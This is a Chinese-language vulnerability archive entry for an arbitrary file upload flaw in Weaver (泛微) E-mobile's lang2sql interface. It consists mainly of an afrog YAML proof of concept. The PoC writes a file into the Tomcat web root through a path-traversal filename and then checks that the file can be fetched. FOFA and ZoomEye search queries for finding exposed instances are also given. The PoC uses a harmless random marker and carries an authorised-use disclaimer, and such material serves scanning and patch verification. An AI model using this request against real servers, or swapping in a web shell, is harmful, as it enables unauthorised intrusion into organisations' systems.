---
title: 'emobile-lang2sql-fileupload: 泛微移动管理平台E-mobile lang2sql接口存在任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微移动管理平台E-mobile
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/emobile-lang2sql-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/sS6DbhMgulwD4PSs8n2hP4bHJNJ6twYJpMP-ejc97nmkQErHSEjjxYUEW6ZdZ1HuxU4Ty6S1pAT2MRPw2zSh3GcijOKtS8xrOmFxJ9T51H0KxLcg9cytzBzn0fXNqBkSzHuvK98EHXIepQ4zBIdyKxayFE5vbg
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA-E-Mobile%E7%A7%BB%E5%8A%A8%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0lang2sql%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_68647219/article/details/134272739
- https://cloud.baidu.com/article/2857359
- https://www.ctfiot.com/143272.html
- https://stack.chaitin.com/poc/detail/3564
- https://cn-sec.com/archives/2182432.html
- https://gitee.com/hxyue/POC1/blob/main/%E6%B3%9B%E5%BE%AEOA-E-Mobile%E7%A7%BB%E5%8A%A8%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0lang2sql%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
---

# emobile-lang2sql-fileupload: 泛微移动管理平台E-mobile lang2sql接口存在任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sS6DbhMgulwD4PSs8n2hP4bHJNJ6twYJpMP-ejc97nmkQErHSEjjxYUEW6ZdZ1HuxU4Ty6S1pAT2MRPw2zSh3GcijOKtS8xrOmFxJ9T51H0KxLcg9cytzBzn0fXNqBkSzHuvK98EHXIepQ4zBIdyKxayFE5vbg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微移动管理平台E-mobile
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: title="移动管理平台-企业管理"zoomeye: app:"泛微移动办公平台e-mobile"

## PoC

```yaml
id: emobile-lang2sql-fileupload

info:
  name: 泛微移动管理平台E-mobile lang2sql接口存在任意文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |-
    fofa: title="移动管理平台-企业管理"
    zoomeye: app:"泛微移动办公平台e-mobile"
  reference:
    - https://mp.weixin.qq.com/s/beQWjJW1pt3vjF3PTvwxLA
  tags: ecology,emobile,fileuplaod
  created: 2023/11/07

set:
  randstr: randomLowercase(6)
  randbody: randomLowercase(56)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /emp/lang2sql?client_type=1&lang_tag=1
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"../../../../appsvr/tomcat/webapps/ROOT/{{randstr}}.txt\"\r\n\
        \r\n\
        {{randbody}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'"errcode"')
  r1:
    request:
      method: GET
      path: /{{randstr}}.txt
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_emobile-lang2sql-fileupload-泛微移动管理平台e-mobile-lang2sql接口存在任意文件上传.yaml`](../../pocs/2025/2025_emobile-lang2sql-fileupload-泛微移动管理平台e-mobile-lang2sql接口存在任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/emobile-lang2sql-fileupload.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA-E-Mobile%E7%A7%BB%E5%8A%A8%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0lang2sql%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_68647219/article/details/134272739
- https://cloud.baidu.com/article/2857359
- https://www.ctfiot.com/143272.html
- https://stack.chaitin.com/poc/detail/3564
- https://cn-sec.com/archives/2182432.html
- https://gitee.com/hxyue/POC1/blob/main/%E6%B3%9B%E5%BE%AEOA-E-Mobile%E7%A7%BB%E5%8A%A8%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0lang2sql%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
